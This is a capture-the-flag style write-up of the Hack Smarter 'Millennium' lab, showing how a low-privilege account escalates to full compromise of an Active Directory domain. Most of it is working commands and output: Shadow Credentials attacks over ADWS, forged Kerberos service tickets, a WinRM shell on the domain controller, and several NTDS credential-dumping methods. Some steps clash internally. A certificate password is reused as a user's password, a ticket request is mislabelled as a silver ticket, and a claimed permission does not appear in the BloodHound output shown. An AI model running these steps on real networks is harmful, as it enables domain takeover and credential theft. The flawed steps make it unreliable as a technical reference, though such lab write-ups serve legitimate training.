---
title: "Millennium"
date: 2026-12-04 00:00:00 +0800
categories: [Hack Smarter Lab]
difficulty: hard
author: 0xmr
platform: Hack Smarter
image: /assets/img/posts/millennium-img-clean.png
---

## Objective

Millennium Corp recently underwent a penetration test that revealed significant exposure through SMB and LDAP-based attack paths. In response, the organization rapidly implemented host-based firewall restrictions and hardened traditional network services across the environment.

Believing these mitigations to be sufficient, Millennium Corp commissioned a follow-up internal black-box penetration assessment from the HackSmarter team under an **assumed breach** scenario.

As the operator, you are placed inside the corporate network. Traditional lateral movement paths such as SMB and LDAP are heavily restricted or monitored, forcing you to rethink conventional Active Directory enumeration and attack strategies.

**Your objectives are to:**

- Enumerate the environment under constrained network conditions
- Identify alternative attack surfaces beyond SMB and LDAP
- Escalate privileges to achieve full domain compromise

Millennium Corp believes their defenses have closed the gaps exposed in the previous assessment. Your task is to prove otherwise.

### Assumed Breach Credentials

```
Username: tester
Password: Pencil Testers
```

---

## Reconnaissance

The target IP was provided. Host-based firewall rules were in place that blocked unauthorized interaction with SMB and LDAP protocols. However, the **ADWS** (Active Directory Web Services) port `9389` was left open.

### Port Scan Overview

```bash
┌──(root💀0xmr)-[/lab-5]
└─# rustscan -a $IP -- -A -Pn
Open 10.0.20.233:53
Open 10.0.20.233:88
Open 10.0.20.233:135
Open 10.0.20.233:139
Open 10.0.20.233:464
Open 10.0.20.233:593
Open 10.0.20.233:3268
Open 10.0.20.233:3269
Open 10.0.20.233:3389
Open 10.0.20.233:5985
Open 10.0.20.233:9389
Open 10.0.20.233:49664
```

**Domain:** `DC01.MILLENNIUM.CORP`

### Why ADWS Matters

When traditional LDAP (389/636) and SMB (445) are restricted by host-based firewalls, **ADWS on port 9389** remains a viable alternative for Active Directory enumeration and manipulation. Tools that speak the ADWS protocol (or wrappers around it) can still interact with the directory.

---

## BloodHound Collection

A custom collection script (`netBRS-ad`) was used to gather BloodHound data under the constrained conditions:

**Source:** [https://github.com/0xmrsecurity/netBRS-ad](https://github.com/0xmrsecurity/netBRS-ad)

```bash
┌──(root💀0xmr)-[/lab-5]
└─# bloodhound2enum
Enter Domain FQDN (dc.example.local):- DC01.MILLENNIUM.CORP
Enter Domain Name (example.local):- MILLENNIUM.CORP
Enter Domain IP Address:- 10.0.20.233
Put Valid Username :- tester
Put valid Password for above user:- 
[*] BloodHound Enumeration script..
[*] Domain: MILLENNIUM.CORP  FQDN: DC01.MILLENNIUM.CORP  DC IP: 10.0.20.233  User: tester
[*] Loot directory: bh_loot_20261204_124109_MILLENNIUM.CORP
```

Quick analysis with `griffon` revealed several high-value relationships:

```
└─# griffon 20261204124209_bloodhound.zip 
[+] extracting 20261204124209_bloodhound.zip
[+] found 7 JSON files in zip
♦ADMINISTRATOR A !X
    < ♦BUILTIN\ADMINISTRATORS
    < GROUP POLICY CREATOR OWNERS
    < ♦DOMAIN ADMINS
    < ♦ENTERPRISE ADMINS
    < SCHEMA ADMINS
    GenericAll(♦MILLENNIUM.CORP)
♦ATHENA A !X
    < ♦DOMAIN ADMINS
    < ♦BUILTIN\ADMINISTRATORS
    AllExtendedRights(♦MILLENNIUM.CORP)
★DC01$ K
    < CERT PUBLISHERS
    < BUILTIN\PRE-WINDOWS 2000 COMPATIBLE ACCESS
    AllowedToDelegate(many)
★SULLY !X
    GenericWrite(★DC01$)
```

---

## Privilege Escalation – Access as `sully`

BloodHound showed that the starting user `tester` had **GenericWrite** (or equivalent) rights that allowed control over the user `sully`.

Because traditional tools such as `bloodyAD` were blocked by the host-based firewall, **SOAPy** (an ADWS-capable tool) was used to perform a **Shadow Credentials** attack.

### Shadow Credentials

Shadow Credentials abuse the `msDS-KeyCredentialLink` attribute. By writing a crafted Key Credential to a target account, an attacker can later authenticate as that account using a certificate without knowing (or changing) the account’s password.

```bash
┌──(root💀0xmr)-[/lab-5]
└─# SOAPy MILLENNIUM.CORP/tester:"Pencil Testers"@DC01.MILLENNIUM.CORP --shadow-creds add --shadow-target sully
[*] Searching for target account: sully
[+] Target found: CN=Sully,OU=ITOps,OU=Departments,DC=MILLENNIUM,DC=CORP
[+] Successfully updated msDS-KeyCredentialLink
[+] Saved PFX certificate: ldUe14lN.pfx
[+] PFX password: DMRSsWE5DxDjtDYBO3s5
```

Authentication with the obtained certificate recovered the NT hash of `sully`:

```bash
┌──(root💀0xmr)-[/lab-5]
└─# certipy-ad auth -pfx 'ldUe14lN.pfx' -dc-ip 10.0.20.233 -password "DMRSsWE5DxDjtDYBO3s5" \
    -ns 10.0.20.233 -domain MILLENNIUM.CORP -username sully
[*] Got TGT
[*] Got hash for 'sully@millennium.corp': aad3b435b51404eeaad3b435b51404ee:7824282ac1df535de6726dac2b68556e
```

The `Cache.json` file produced by the collector also provided a useful offline mapping of SIDs to account names, reducing the need for live LDAP queries.

---

## Lateral Movement – Compromising `DC01$`

From the `sully` account, BloodHound showed **GenericWrite** over the computer account `DC01$`.

A second Shadow Credentials attack was performed against the Domain Controller machine account:

```bash
┌──(root💀0xmr)-[/lab-5]
└─# SOAPy MILLENNIUM.CORP/sully:"DMRSsWE5DxDjtDYBO3s5"@DC01.MILLENNIUM.CORP --shadow-creds add --shadow-target "DC01$" -k
[+] Successfully updated msDS-KeyCredentialLink
[+] Saved PFX certificate: XiVLwdi3.pfx
[+] PFX password: GaiaqxU9p2JzL9DcnmLk
```

The machine account hash was recovered:

```bash
┌──(root💀0xmr)-[/lab-5]
└─# certipy-ad auth -pfx 'XiVLwdi3.pfx' -dc-ip 10.0.20.233 -password "GaiaqxU9p2JzL9DcnmLk" \
    -ns 10.0.20.233 -domain MILLENNIUM.CORP -username "DC01$"
[*] Got hash for 'dc01$@millennium.corp': aad3b435b51404eeaad3b435b51404ee:10f63a2e900a3b8168252fb9584a3130
```

Direct authentication attempts with the machine account hash (WinRM / local-auth) failed. Machine accounts have restrictions that often prevent interactive or service logons via WinRM.

---

## Domain Privilege Escalation – Silver Ticket

To gain usable administrative access, a **Silver Ticket** (S4U2Self) was forged to impersonate the Domain Admin account **ATHENA** for the HTTP service (WinRM).

First, high-value accounts were identified:

```bash
┌──(root💀0xmr)-[/lab-5]
└─# SOAPy MILLENNIUM.CORP/sully:"DMRSsWE5DxDjtDYBO3s5"@DC01.MILLENNIUM.CORP --admin --show | grep -iE 'memberOf: CN=Domain Admins' -B15 | grep -i 'name'
name: ATHENA
```

Silver Ticket generation:

```bash
┌──(root💀0xmr)-[/lab-5]
└─# impacket-getST -spn HTTP/DC01.MILLENNIUM.CORP -impersonate athena -dc-ip 10.0.20.233 \
    -k -no-pass 'MILLENNIUM.CORP/DC01$' -self -altservice HTTP/DC01.MILLENNIUM.CORP
[*] Impersonating athena
[*] Saving ticket in athena@HTTP_DC01.MILLENNIUM.CORP@MILLENNIUM.CORP.ccache
```

```bash
┌──(root💀0xmr)-[/lab-5]
└─# export KRB5CCNAME=athena@HTTP_DC01.MILLENNIUM.CORP@MILLENNIUM.CORP.ccache

┌──(root💀0xmr)-[/lab-5]
└─# evil-winrm -i DC01.MILLENNIUM.CORP -r MILLENNIUM.CORP
*Evil-WinRM* PS C:\Users\ATHENA\Documents>
```

At this point full administrative access on the Domain Controller was obtained.

---

## Domain Dominance – NTDS Extraction

Several methods were used to extract domain credentials:

### 1. DiskShadow + Robocopy (Offline NTDS Copy)

A DiskShadow script was used to create a volume shadow copy, allowing the locked `ntds.dit` file to be copied:

```bash
set context persistent nowriters
add volume c: alias viper
create
expose %viper% x:
```

```powershell
diskshadow /s viper.dsh
robocopy /b x:\windows\ntds . ntds.dit
reg save hklm\system system
reg save hklm\sam sam
```

The files were then dumped offline with `impacket-secretsdump`.

### 2. Kerberos Secretsdump (DCSync-style)

```bash
┌──(root💀0xmr)-[/lab-5]
└─# KRB5CCNAME=athena@HTTP_DC01.MILLENNIUM.CORP@MILLENNIUM.CORP.ccache \
    impacket-secretsdump -k -no-pass -outputfile 'dcsync' -dc-ip "10.0.20.233" @"DC01.MILLENNIUM.CORP"
```

### 3. In-Memory Dump with silph.exe

```powershell
*Evil-WinRM* PS C:\Users\ATHENA\Documents> ./silph.exe -dcc2 -lsa -sam
```

### 4. NetExec NTDS Module

```bash
┌──(root💀0xmr)-[/lab-5]
└─# nxc smb DC01.MILLENNIUM.CORP --use-kcache --ntds
[+] MILLENNIUM.CORP\athena from ccache (Pwn3d!)
[+] Dumping the NTDS...
```

---

## Attack Path Summary

1. **Assumed breach** with `tester` credentials  
2. **ADWS (9389)** used for enumeration because SMB/LDAP were firewalled  
3. **Shadow Credentials** (via SOAPy) on `sully`  
4. **Shadow Credentials** on `DC01$` from `sully`  
5. **Silver Ticket** (S4U2Self) impersonating Domain Admin `ATHENA` for WinRM  
6. Multiple methods of **NTDS / credential extraction** → Full domain compromise  

This engagement demonstrates that blocking classic protocols (SMB/LDAP) is insufficient when alternative interfaces such as ADWS remain available, and when ACL-based attacks (Shadow Credentials) combined with Kerberos ticket abuse (Silver Tickets) can still achieve Domain Admin privileges.
